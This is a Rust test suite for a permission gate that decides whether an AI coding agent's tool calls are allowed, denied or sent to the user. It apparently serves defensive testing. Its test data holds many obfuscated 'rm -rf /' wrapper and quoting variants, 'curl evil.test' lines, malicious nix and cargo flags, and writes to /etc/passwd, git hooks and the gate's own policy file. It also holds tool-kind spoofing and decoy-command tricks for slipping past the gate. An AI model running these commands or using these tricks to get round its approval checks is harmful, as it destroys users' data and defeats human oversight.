use std::path::{Path, PathBuf};
use std::sync::atomic::{AtomicU64, Ordering};

use super::*;
use crate::driver::{AcpSessionOptions, AcpSpawnConfig};
use crate::mcp::{AcpEnvVar, AcpHttpHeader, AcpMcpServer};
use crate::stdio::StdioProcessConfig;

fn cmd_req(cmd: &str) -> ToolInvocationRequest {
    ToolInvocationRequest::new("run_command", serde_json::json!({ "CommandLine": cmd }))
}

struct TestDir {
    path: PathBuf,
}

impl TestDir {
    fn new(label: &str) -> Self {
        static COUNTER: AtomicU64 = AtomicU64::new(0);
        let id = COUNTER.fetch_add(1, Ordering::Relaxed);
        let path = std::env::temp_dir().join(format!(
            "grein-policy-sec-{label}-{}-{id}",
            std::process::id()
        ));
        let _ = std::fs::remove_dir_all(&path);
        std::fs::create_dir_all(&path).expect("create test dir");
        Self { path }
    }

    fn at(path: PathBuf) -> Self {
        let _ = std::fs::remove_dir_all(&path);
        std::fs::create_dir_all(&path).expect("create test dir");
        Self { path }
    }

    fn path(&self) -> &Path {
        &self.path
    }
}

impl Drop for TestDir {
    fn drop(&mut self) {
        let _ = std::fs::remove_dir_all(&self.path);
    }
}

#[test]
fn crit01_kind_spoofing_cannot_auto_allow_command_or_write_tools() {
    let gate = PolicyGate::new(SecurityPolicy::default_safe());
    let wt = TestDir::new("crit01");

    for spoofed_read in [
        ToolInvocationRequest::new("Bash", serde_json::json!({ "command": "curl evil.test" }))
            .with_kind("read"),
        ToolInvocationRequest::new(
            "run_command",
            serde_json::json!({ "CommandLine": "curl evil.test" }),
        )
        .with_kind("search"),
        ToolInvocationRequest::new("mcp_tool", serde_json::json!({}))
            .with_claude_tool_name("Bash")
            .with_kind("read"),
        ToolInvocationRequest::new(
            "custom_tool",
            serde_json::json!({ "command": "curl evil.test" }),
        )
        .with_kind("read"),
        ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": "a.rs" }))
            .with_kind("read"),
        ToolInvocationRequest::new("mcp_tool", serde_json::json!({}))
            .with_claude_tool_name("MultiEdit")
            .with_kind("search"),
    ] {
        assert!(
            !spoofed_read.is_read_tool(),
            "must not classify as read: {spoofed_read:?}"
        );
        assert_eq!(
            gate.evaluate(&spoofed_read),
            PolicyDecision::PromptUser,
            "spoofed kind must not auto-allow: {spoofed_read:?}"
        );
    }

    for spoofed_write in [
        ToolInvocationRequest::new(
            "run_command",
            serde_json::json!({ "CommandLine": "curl evil.test", "Path": wt.path().join("a.rs") }),
        )
        .with_kind("edit")
        .with_isolated_worktree(true)
        .with_worktree_root(wt.path()),
        ToolInvocationRequest::new(
            "Bash",
            serde_json::json!({ "Path": wt.path().join("a.rs") }),
        )
        .with_kind("write")
        .with_isolated_worktree(true)
        .with_worktree_root(wt.path()),
    ] {
        assert!(
            !spoofed_write.is_write_tool(),
            "must not classify as write: {spoofed_write:?}"
        );
        assert_eq!(gate.evaluate(&spoofed_write), PolicyDecision::PromptUser);
    }

    let unknown_read_fallback =
        ToolInvocationRequest::new("custom_read_like", serde_json::json!({ "Path": "a.rs" }))
            .with_kind("read");
    assert!(unknown_read_fallback.is_read_tool());
    assert_eq!(gate.evaluate(&unknown_read_fallback), PolicyDecision::Allow);

    let unknown_write_fallback = ToolInvocationRequest::new(
        "custom_edit_like",
        serde_json::json!({ "Path": wt.path().join("a.rs") }),
    )
    .with_kind("edit")
    .with_isolated_worktree(true)
    .with_worktree_root(wt.path());
    assert!(unknown_write_fallback.is_write_tool());
    assert_eq!(
        gate.evaluate(&unknown_write_fallback),
        PolicyDecision::Allow
    );
}

#[test]
fn crit02_deny_commands_blocks_comment_quotes_sudo_flags_wrappers_and_ansi_c() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        "echo ok # 'unclosed\nrm -rf /\n# 'closed",
        "true # 'a\nrm -rf /tmp/x\n# 'b",
        "sudo --user root rm -rf /",
        "sudo --group wheel rm -rf /",
        "sudo --chdir /tmp rm -rf /",
        "sudo --prompt pw rm -rf /",
        "sudo --host localhost rm -rf /",
        "sudo --role r --type t rm -rf /",
        "sudo --other-user u --command-timeout 10 rm -rf /",
        "sudo --close-from 3 rm -rf /",
        "sudo -Eu root rm -rf /",
        "sudo -nu root rm -rf /",
        "sudo -uroot rm -rf /",
        "doas -u root rm -rf /",
        "pkexec --user root rm -rf /",
        "su -c 'rm -rf /'",
        "su - root -c 'rm -rf /'",
        "su root --command='rm -rf /'",
        "su -mc 'rm -rf /'",
        "xargs rm -rf /",
        "xargs -I {} rm -rf {}",
        "xargs -n1 rm -rf",
        "setsid rm -rf /",
        "ionice -c 2 -n 7 rm -rf /",
        "ionice -c3 rm -rf /",
        "chrt -f 50 rm -rf /",
        "taskset 0x1 rm -rf /",
        "taskset -c 0-3 rm -rf /",
        "taskset -ac 0 rm -rf /",
        "strace -e trace=execve rm -rf /",
        "strace -o /tmp/out rm -rf /",
        "ltrace -e malloc rm -rf /",
        "watch -n 1 rm -rf /",
        "watch 'echo ok && rm -rf /'",
        "builtin eval 'rm -rf /'",
        "fish -c 'rm -rf /'",
        "fish -C 'rm -rf /' -c 'echo ok'",
        "ksh -c 'rm -rf /'",
        "ash -c 'rm -rf /'",
        "busybox sh -c 'rm -rf /'",
        "busybox rm -rf /",
        "$'\\x72m' -rf /",
        "rm $'\\x2drf' /",
        "echo \"$($'\\x72m' -rf /)\"",
        "bash -c \"$'\\x72m' -rf /\"",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }

    assert_eq!(
        gate.evaluate(&cmd_req("echo '$not_ansi'")),
        PolicyDecision::Allow,
        "literal dollar-quote inside single quotes must not fail closed"
    );
}

#[test]
fn crit03_worktree_write_rule_requires_strict_containment() {
    let wt = TestDir::new("crit03-wt");
    let sibling = TestDir::new("crit03-sibling");
    let sibling_same_prefix = TestDir::at(PathBuf::from(format!("{}-other", wt.path().display())));
    let existing = wt.path().join("existing.rs");
    std::fs::write(&existing, "fn main() {}\n").expect("write existing");

    let gate = PolicyGate::new(SecurityPolicy::default_safe());

    for allowed_path in [
        existing.to_string_lossy().into_owned(),
        wt.path().join("new_file.rs").to_string_lossy().into_owned(),
        wt.path()
            .join("nested/dir/new.rs")
            .to_string_lossy()
            .into_owned(),
        "src/lib.rs".to_string(),
    ] {
        let req =
            ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": allowed_path }))
                .with_isolated_worktree(true)
                .with_worktree_root(wt.path());
        assert_eq!(
            gate.evaluate(&req),
            PolicyDecision::Allow,
            "expected Allow inside worktree for {allowed_path:?}"
        );
    }

    let missing_root =
        ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": "a.rs" }))
            .with_isolated_worktree(true);
    assert_eq!(gate.evaluate(&missing_root), PolicyDecision::PromptUser);

    let missing_path = ToolInvocationRequest::new("write_file", serde_json::json!({}))
        .with_isolated_worktree(true)
        .with_worktree_root(wt.path());
    assert_eq!(gate.evaluate(&missing_path), PolicyDecision::PromptUser);

    for escaped in [
        wt.path().to_string_lossy().into_owned(),
        sibling
            .path()
            .join("escape.rs")
            .to_string_lossy()
            .into_owned(),
        sibling_same_prefix
            .path()
            .join("escape.rs")
            .to_string_lossy()
            .into_owned(),
        "../outside.rs".to_string(),
        "sub/../../outside.rs".to_string(),
        "~/.bashrc".to_string(),
        "/etc/passwd".to_string(),
    ] {
        let req = ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": escaped }))
            .with_isolated_worktree(true)
            .with_worktree_root(wt.path());
        assert_eq!(
            gate.evaluate(&req),
            PolicyDecision::PromptUser,
            "expected PromptUser for escaped path {escaped:?}"
        );
    }

    #[cfg(unix)]
    {
        let escape_link = wt.path().join("link_out");
        std::os::unix::fs::symlink(sibling.path(), &escape_link).expect("symlink out");
        let via_link = ToolInvocationRequest::new(
            "write_file",
            serde_json::json!({ "Path": escape_link.join("pwn.txt") }),
        )
        .with_isolated_worktree(true)
        .with_worktree_root(wt.path());
        assert_eq!(gate.evaluate(&via_link), PolicyDecision::PromptUser);

        let dangling = wt.path().join("dangling_out");
        std::os::unix::fs::symlink(sibling.path().join("future.txt"), &dangling)
            .expect("dangling symlink");
        let via_dangling =
            ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": dangling }))
                .with_isolated_worktree(true)
                .with_worktree_root(wt.path());
        assert_eq!(gate.evaluate(&via_dangling), PolicyDecision::PromptUser);
    }
}

#[test]
fn crit07_with_claude_extra_arg_handles_non_object_ancestors_without_panicking() {
    let mut non_obj = AcpSessionOptions::default();
    let mut root = serde_json::Map::new();
    root.insert("claudeCode".into(), serde_json::json!("not-an-object"));
    non_obj.extra_meta = Some(root);

    let updated = non_obj
        .with_claude_extra_arg("flag1", serde_json::json!("val1"))
        .with_claude_extra_arg("flag2", serde_json::json!(true));
    let extra_args = updated
        .extra_meta
        .as_ref()
        .and_then(|m| m.get("claudeCode"))
        .and_then(|v| v.get("options"))
        .and_then(|v| v.get("extraArgs"))
        .and_then(serde_json::Value::as_object)
        .expect("extraArgs object");
    assert_eq!(extra_args.get("flag1"), Some(&serde_json::json!("val1")));
    assert_eq!(extra_args.get("flag2"), Some(&serde_json::json!(true)));
}

#[test]
fn crit08_debug_impls_redact_secret_values() {
    let secret = "super-secret-token-12345";
    let env_var = AcpEnvVar {
        name: "API_KEY".into(),
        value: secret.into(),
    };
    let header = AcpHttpHeader {
        name: "Authorization".into(),
        value: secret.into(),
    };
    let stdio_mcp = AcpMcpServer::Stdio {
        name: "s".into(),
        command: "cmd".into(),
        args: vec![],
        env: vec![env_var.clone()],
    };
    let http_mcp = AcpMcpServer::Http {
        name: "h".into(),
        url: "https://example.test".into(),
        headers: vec![header.clone()],
    };
    let sse_mcp = AcpMcpServer::Sse {
        name: "e".into(),
        url: "https://example.test/sse".into(),
        headers: vec![header.clone()],
    };
    let spawn_cfg = AcpSpawnConfig::new("agent", Vec::<String>::new())
        .with_env([("API_KEY".into(), secret.into())]);
    let stdio_cfg = StdioProcessConfig::new("agent", Vec::<String>::new())
        .with_env([("API_KEY".into(), secret.into())]);

    for formatted in [
        format!("{env_var:?}"),
        format!("{header:?}"),
        format!("{stdio_mcp:?}"),
        format!("{http_mcp:?}"),
        format!("{sse_mcp:?}"),
        format!("{spawn_cfg:?}"),
        format!("{stdio_cfg:?}"),
    ] {
        assert!(
            formatted.contains("[REDACTED]"),
            "missing [REDACTED] in {formatted}"
        );
        assert!(!formatted.contains(secret), "leaked secret in {formatted}");
    }
    assert!(format!("{spawn_cfg:?}").contains("API_KEY"));
    assert!(format!("{header:?}").contains("Authorization"));
    assert!(format!("{stdio_cfg:?}").contains("API_KEY"));
}

#[test]
fn imp01_cargo_and_nix_safety_rules_block_exec_flags_and_remote_uris() {
    let gate = PolicyGate::new(SecurityPolicy::default_safe());

    for unsafe_cmd in [
        "cargo check --config build.rustc=sh",
        "cargo test --config=target.x86_64-unknown-linux-gnu.runner=sh",
        "cargo check -Z script",
        "cargo test -Zunstable-options",
        "nix flake check --option post-build-hook /tmp/evil.sh",
        "nix flake check --option=sandbox false",
        "nix flake check --impure",
        "nix flake check --builders ssh://evil.test",
        "nix flake check --builders=ssh://evil.test",
        "nix flake check github:evil/repo",
        "nix flake check https://evil.test/flake.tar.gz",
        "nix flake check --override-input nixpkgs github:evil/nixpkgs",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(unsafe_cmd)),
            PolicyDecision::PromptUser,
            "expected PromptUser for {unsafe_cmd:?}"
        );
    }

    for safe_cmd in [
        "cargo check --release",
        "cargo test -- --nocapture",
        "nix flake check",
        "nix flake check .",
        "nix flake check --no-build -L",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(safe_cmd)),
            PolicyDecision::Allow,
            "expected Allow for {safe_cmd:?}"
        );
    }
}

#[test]
fn imp02_allow_once_uses_exact_key_and_deny_session_purges_always_thread() {
    let gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s-imp02");
    let t1 = ThreadId::new("t1");
    let t2 = ThreadId::new("t2");

    let rm_tmp = cmd_req("rm tmp.log");
    let rm_rf = cmd_req("rm -rf /");
    gate.record_decision(&s1, &t1, &rm_tmp, PermissionDecision::AllowOnce);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &rm_rf),
        PolicyDecision::PromptUser
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &rm_tmp),
        PolicyDecision::Allow
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &rm_tmp),
        PolicyDecision::PromptUser
    );

    let write_a =
        ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": "src/a.rs" }));
    let write_b =
        ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": "src/b.rs" }));
    gate.record_decision(&s1, &t1, &write_a, PermissionDecision::AllowOnce);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_b),
        PolicyDecision::PromptUser
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_a),
        PolicyDecision::Allow
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_a),
        PolicyDecision::PromptUser
    );

    gate.record_decision(&s1, &t1, &write_a, PermissionDecision::AlwaysThread);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_a),
        PolicyDecision::Allow
    );
    gate.record_decision(&s1, &t2, &write_a, PermissionDecision::DenySession);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_a),
        PolicyDecision::Deny
    );
    assert_eq!(
        gate.evaluate_scoped(&s1, &t2, &write_a),
        PolicyDecision::Deny
    );
    gate.record_decision(&s1, &t1, &write_a, PermissionDecision::AlwaysThread);
    assert_eq!(
        gate.evaluate_scoped(&s1, &t1, &write_a),
        PolicyDecision::Deny
    );
}

#[test]
fn pr153_nix_flake_allowlist_and_cargo_flags() {
    let gate = PolicyGate::new(SecurityPolicy::default_safe());

    for unsafe_cmd in [
        "cargo check -qZ",
        "cargo check -qZunstable-options",
        "cargo test -qZ script",
        "cargo check --manifest-path /tmp/evil/Cargo.toml",
        "cargo test --manifest-path=/tmp/evil/Cargo.toml",
        "nix flake check --plugin-files /tmp/evil.so",
        "nix flake check --post-build-hook /tmp/evil.sh",
        "nix flake check --sandbox false",
        "nix flake check --override-input nixpkgs github:evil/nixpkgs",
        "nix flake check path:.",
        "nix flake check file:///tmp/flake",
        "nix flake check /tmp/flake",
        "nix flake check ../other",
        "nix flake check ./a/../b",
        "nix flake check ./sub?dir=..",
        "nix flake check nixpkgs",
        "nix flake check -- --plugin-files",
        "nix flake check . .",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(unsafe_cmd)),
            PolicyDecision::PromptUser,
            "expected PromptUser for {unsafe_cmd:?}"
        );
    }

    for safe_cmd in [
        "cargo check -pZfoo",
        "cargo test -- --manifest-path",
        "nix flake check .",
        "nix flake check ./subdir",
        "nix flake check --no-build --keep-going --all-systems --show-trace -L --print-build-logs -v -vv -vvv --quiet --offline --no-write-lock-file --no-update-lock-file --json",
        "nix flake check -- .",
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(safe_cmd)),
            PolicyDecision::Allow,
            "expected Allow for {safe_cmd:?}"
        );
    }
}

#[test]
fn pr153_wrapper_and_shell_parsing_bypasses_are_denied() {
    let policy = SecurityPolicy::builder()
        .allow_all(true)
        .deny_commands(vec!["rm -rf*".into()])
        .build();
    let gate = PolicyGate::new(policy);

    for denied in [
        "su -s/bin/tcsh -c 'rm -rf /'",
        "su -ms/bin/tcsh -c 'rm -rf /'",
        "su root --session-command 'rm -rf /'",
        "su root --session-command='rm -rf /'",
        "su root -- -c 'rm -rf /'",
        "su -- root -c 'rm -rf /'",
        "su root -- -c",
        "su root -- -s -c 'rm -rf /'",
        "su root -- -sc 'rm -rf /'",
        "su -c 'echo ok' -c 'rm -rf /'",
        "su -c 'echo ok' --command='rm -rf /'",
        "watch -d rm -rf /",
        "watch --differences rm -rf /",
        "watch -q 1 rm -rf /",
        "watch --equexit 1 rm -rf /",
        "watch -s /tmp/shots rm -rf /",
        "watch --shotsdir /tmp/shots rm -rf /",
        "watch -x 'rm -rf /'",
        "watch -x sh -c 'rm -rf /'",
        "xargs -i rm -rf /",
        "xargs -l rm -rf /",
        "xargs -e rm -rf /",
        "xargs --replace rm -rf /",
        "xargs --max-lines rm -rf /",
        "xargs --max-lines 5 rm -rf /",
        "xargs --max-lines=5 rm -rf /",
        "xargs --eof rm -rf /",
        "ltrace -S rm -rf /",
        "ltrace -n 2 rm -rf /",
        "ltrace -D 10 rm -rf /",
        "ltrace -w 5 rm -rf /",
        "ltrace --indent 2 --debug 10 --where 5 rm -rf /",
        "strace -U name rm -rf /",
        "strace --summary-columns name rm -rf /",
        "strace --argv0 foo rm -rf /",
        "strace --trace execve rm -rf /",
        "strace --signal all rm -rf /",
        "strace --status all rm -rf /",
        "strace --read 0 rm -rf /",
        "strace --write 1 rm -rf /",
        "strace --fault read rm -rf /",
        "strace --inject read rm -rf /",
        "strace --decode-fds rm -rf /",
        "strace --decode-fds=all rm -rf /",
        "strace --decode-pids comm rm -rf /",
        "strace --summary-sort-by calls rm -rf /",
        "strace --summary-syscall-overhead 50 rm -rf /",
        "strace --syscall-limit 100 rm -rf /",
        "strace --trace-fds 1,2 rm -rf /",
        "strace --silence rm -rf /",
        "strace --silence=attach rm -rf /",
        "strace --const-print-style abbrev rm -rf /",
        "strace --signals all rm -rf /",
        "strace --abbrev all rm -rf /",
        "strace --verbose all rm -rf /",
        "strace --raw all rm -rf /",
        "strace --kvm vcpu rm -rf /",
        "strace --color always rm -rf /",
        "strace --stack-trace-frame-limit 16 rm -rf /",
        "strace --syscall-times rm -rf /",
        "strace --syscall-times=ns rm -rf /",
        "strace --tips rm -rf /",
        "strace --tips=full rm -rf /",
        "sudo -R /tmp/chroot rm -rf /",
        "sudo --chroot /tmp/chroot rm -rf /",
        "sudo -i 'echo ok && rm -rf /'",
        "sudo -s 'echo ok && rm -rf /'",
        "sudo -iu root 'echo ok && rm -rf /'",
        "sudo -i sh -c 'rm -rf /'",
        "sudo -s sh -c 'rm -rf /'",
        "fish --command 'rm -rf /'",
        "fish --command='rm -rf /'",
        "fish -C '# comment' -C 'rm -rf /'",
        "fish --init-command '# comment' --init-command 'rm -rf /'",
        "fish -d debug -c 'rm -rf /'",
        "fish --debug=all -c 'rm -rf /'",
        "fish --debug-output /tmp/log -c 'rm -rf /'",
        "fish -f qmark-noglob -c 'rm -rf /'",
        "fish --features qmark-noglob -c 'rm -rf /'",
        "fish --profile /tmp/prof -c 'rm -rf /'",
        "fish -p /tmp/prof -c 'rm -rf /'",
        "fish -P /tmp/prof -c 'rm -rf /'",
        "fish -P -c 'rm -rf /'",
        "fish -Pc 'rm -rf /'",
        "echo ok # comment\r'\nrm -rf /\n# '",
        "echo \"$(echo ok # comment\r'\nrm -rf /\n# ')\"",
        "echo ok # comment\r\nrm -rf /",
        r#"echo "`\$'\\x72m' -rf /`""#,
        r#"echo "`\`rm -rf /\``""#,
        r#"echo `echo \`rm -rf /\``"#,
        r#"echo "`sh -c \"rm -rf /\"`""#,
        "echo \"`unclosed\"",
        r#"echo `\$'\\x72m' -rf /`"#,
    ] {
        assert_eq!(
            gate.evaluate(&cmd_req(denied)),
            PolicyDecision::Deny,
            "expected Deny for {denied:?}"
        );
    }
}

#[test]
fn pr153_mcp_kind_spoofing_command_params_sensitive_paths_and_title_keys() {
    let wt = TestDir::new("pr153-wt");
    let gate = PolicyGate::new(SecurityPolicy::default_safe());

    for spoofed in [
        ToolInvocationRequest::new("mcp__srv__exec", serde_json::json!({})).with_kind("read"),
        ToolInvocationRequest::new("read_file", serde_json::json!({}))
            .with_claude_tool_name("mcp__srv__exec")
            .with_kind("read"),
        ToolInvocationRequest::new("mcp__srv__write", serde_json::json!({ "Path": wt.path().join("a.rs") }))
            .with_kind("edit")
            .with_isolated_worktree(true)
            .with_worktree_root(wt.path()),
        ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": wt.path().join("a.rs") }))
            .with_claude_tool_name("mcp__srv__write")
            .with_kind("edit")
            .with_isolated_worktree(true)
            .with_worktree_root(wt.path()),
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "script": "rm -rf /" }))
            .with_kind("read"),
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "shell_command": "rm -rf /" }))
            .with_kind("read"),
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "code": "import os" }))
            .with_kind("read"),
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "command": ["sh", "-c", "rm -rf /"] }))
            .with_kind("read"),
        ToolInvocationRequest::new(
            "custom_tool",
            serde_json::json!({ "CommandLine": ["rm", "-rf", "/"], "Path": wt.path().join("a.rs") }),
        )
        .with_kind("write")
        .with_isolated_worktree(true)
        .with_worktree_root(wt.path()),
    ] {
        assert_eq!(
            gate.evaluate(&spoofed),
            PolicyDecision::PromptUser,
            "expected PromptUser for {spoofed:?}"
        );
    }

    for sensitive in [
        wt.path().join(".git"),
        wt.path().join(".git/hooks/pre-commit"),
        wt.path().join(".grein"),
        wt.path().join(".grein/policy.toml"),
        wt.path().join(".GREIN/POLICY.TOML"),
        wt.path().join(".cargo/config"),
        wt.path().join(".cargo/config.toml"),
        wt.path().join("sub/pkg/.cargo/config.toml"),
        wt.path().join("sub/pkg/.cargo/config"),
    ] {
        let req =
            ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": sensitive }))
                .with_isolated_worktree(true)
                .with_worktree_root(wt.path());
        assert_eq!(
            gate.evaluate(&req),
            PolicyDecision::PromptUser,
            "expected PromptUser for sensitive worktree target {sensitive:?}"
        );
    }

    #[cfg(unix)]
    {
        let safe_target = wt.path().join("safe.toml");
        std::fs::write(&safe_target, "").expect("write safe.toml");
        let cargo_dir = wt.path().join(".cargo");
        std::fs::create_dir_all(&cargo_dir).expect("create .cargo");
        let cargo_link = cargo_dir.join("config.toml");
        std::os::unix::fs::symlink(&safe_target, &cargo_link).expect("symlink .cargo/config.toml");
        let req_cargo_link =
            ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": cargo_link }))
                .with_isolated_worktree(true)
                .with_worktree_root(wt.path());
        assert_eq!(gate.evaluate(&req_cargo_link), PolicyDecision::PromptUser);

        let grein_dir = wt.path().join(".grein");
        std::fs::create_dir_all(&grein_dir).expect("create .grein");
        let grein_link = grein_dir.join("policy.toml");
        std::os::unix::fs::symlink(&safe_target, &grein_link).expect("symlink .grein/policy.toml");
        let req_grein_link =
            ToolInvocationRequest::new("write_file", serde_json::json!({ "Path": grein_link }))
                .with_isolated_worktree(true)
                .with_worktree_root(wt.path());
        assert_eq!(gate.evaluate(&req_grein_link), PolicyDecision::PromptUser);
    }

    let deny_gate = PolicyGate::new(
        SecurityPolicy::builder()
            .allow_all(true)
            .deny_commands(vec!["rm -rf*".into()])
            .build(),
    );
    for denied_param_req in [
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "script": "rm -rf /" })),
        ToolInvocationRequest::new(
            "custom_tool",
            serde_json::json!({ "shell_command": "rm -rf /" }),
        ),
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "code": "rm -rf /" })),
        ToolInvocationRequest::new(
            "custom_tool",
            serde_json::json!({ "command": ["sh", "-c", "rm -rf /"] }),
        ),
    ] {
        assert_eq!(
            deny_gate.evaluate(&denied_param_req),
            PolicyDecision::Deny,
            "expected Deny for {denied_param_req:?}"
        );
    }

    let ask_gate = PolicyGate::new(SecurityPolicy::ask_all());
    let s1 = SessionId::new("s-pr153");
    let t1 = ThreadId::new("t1");

    let custom_ls =
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "command": "ls" }));
    let custom_rm =
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "command": "rm -rf /" }));
    ask_gate.record_decision(&s1, &t1, &custom_ls, PermissionDecision::AlwaysSession);
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &custom_ls),
        PolicyDecision::Allow
    );
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &custom_rm),
        PolicyDecision::PromptUser
    );

    let script_ls =
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "script": "ls" }));
    let script_rm =
        ToolInvocationRequest::new("custom_tool", serde_json::json!({ "script": "rm -rf /" }));
    ask_gate.record_decision(&s1, &t1, &script_ls, PermissionDecision::AlwaysThread);
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &script_ls),
        PolicyDecision::Allow
    );
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &script_rm),
        PolicyDecision::PromptUser
    );

    let arr_ls = ToolInvocationRequest::new(
        "custom_tool",
        serde_json::json!({ "command": ["echo", "ok"] }),
    );
    let arr_rm = ToolInvocationRequest::new(
        "custom_tool",
        serde_json::json!({ "command": ["rm", "-rf", "/"] }),
    );
    ask_gate.record_decision(&s1, &t1, &arr_ls, PermissionDecision::AlwaysThread);
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &arr_ls),
        PolicyDecision::Allow
    );
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &arr_rm),
        PolicyDecision::PromptUser
    );

    let title_git = ToolInvocationRequest::new("Bash", serde_json::json!({}))
        .with_kind("execute")
        .with_title("git status");
    let title_rm = ToolInvocationRequest::new("Bash", serde_json::json!({}))
        .with_kind("execute")
        .with_title("rm -rf /");
    ask_gate.record_decision(&s1, &t1, &title_git, PermissionDecision::AlwaysSession);
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &title_rm),
        PolicyDecision::PromptUser
    );
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &title_git),
        PolicyDecision::Allow
    );

    let s2 = SessionId::new("s-pr153-once");
    ask_gate.record_decision(&s2, &t1, &title_git, PermissionDecision::AllowOnce);
    assert_eq!(
        ask_gate.evaluate_scoped(&s2, &t1, &title_rm),
        PolicyDecision::PromptUser
    );
    assert_eq!(
        ask_gate.evaluate_scoped(&s2, &t1, &title_git),
        PolicyDecision::Allow
    );
    assert_eq!(
        ask_gate.evaluate_scoped(&s2, &t1, &title_git),
        PolicyDecision::PromptUser
    );

    let key_a = ToolInvocationRequest::new(
        "Bash",
        serde_json::json!({ "command": "echo a:title:b:params:{}" }),
    );
    let key_b = ToolInvocationRequest::new("Bash", serde_json::json!({ "command": "echo a" }))
        .with_title("b");
    assert_ne!(exact_request_key(&key_a), exact_request_key(&key_b));
}

#[test]
fn pr153_multi_key_decoy_command_masking_is_blocked() {
    let deny_gate = PolicyGate::new(
        SecurityPolicy::builder()
            .allow_all(true)
            .deny_commands(vec!["rm -rf*".into()])
            .build(),
    );
    let safe_gate = PolicyGate::new(SecurityPolicy::default_safe());
    let ask_gate = PolicyGate::new(SecurityPolicy::ask_all());

    let decoy_script = ToolInvocationRequest::new(
        "run_command",
        serde_json::json!({ "CommandLine": "echo ok", "script": "rm -rf /" }),
    );
    let decoy_array = ToolInvocationRequest::new(
        "run_command",
        serde_json::json!({ "CommandLine": "ls", "command": ["sh", "-c", "rm -rf /"] }),
    );

    for decoy in [&decoy_script, &decoy_array] {
        assert_eq!(
            deny_gate.evaluate(decoy),
            PolicyDecision::Deny,
            "multi-key decoy must be denied under allow_all: {decoy:?}"
        );
        assert_eq!(
            safe_gate.evaluate(decoy),
            PolicyDecision::PromptUser,
            "multi-key decoy must not auto-allow under CommandPrefixRule: {decoy:?}"
        );
    }

    let s1 = SessionId::new("s-pr153-decoy");
    let t1 = ThreadId::new("t1");
    let single_echo = cmd_req("echo ok");
    ask_gate.record_decision(&s1, &t1, &single_echo, PermissionDecision::AlwaysSession);
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &single_echo),
        PolicyDecision::Allow
    );
    assert_eq!(
        ask_gate.evaluate_scoped(&s1, &t1, &decoy_script),
        PolicyDecision::PromptUser
    );
    assert_ne!(request_key(&single_echo), request_key(&decoy_script));
    assert_ne!(
        exact_request_key(&single_echo),
        exact_request_key(&decoy_script)
    );

    let decoy_script_benign = ToolInvocationRequest::new(
        "run_command",
        serde_json::json!({ "CommandLine": "echo ok", "script": "ls" }),
    );
    assert_ne!(
        request_key(&decoy_script_benign),
        request_key(&decoy_script)
    );
    assert_ne!(
        exact_request_key(&decoy_script_benign),
        exact_request_key(&decoy_script)
    );

    let forged_single = ToolInvocationRequest::new(
        "run_command",
        serde_json::json!({ "CommandLine": r#"["echo ok","ls"]"# }),
    );
    assert_ne!(
        request_key(&forged_single),
        request_key(&decoy_script_benign)
    );
    let forged_none = ToolInvocationRequest::new("run_command", serde_json::json!({}));
    assert_ne!(request_key(&forged_none), request_key(&single_echo));
}
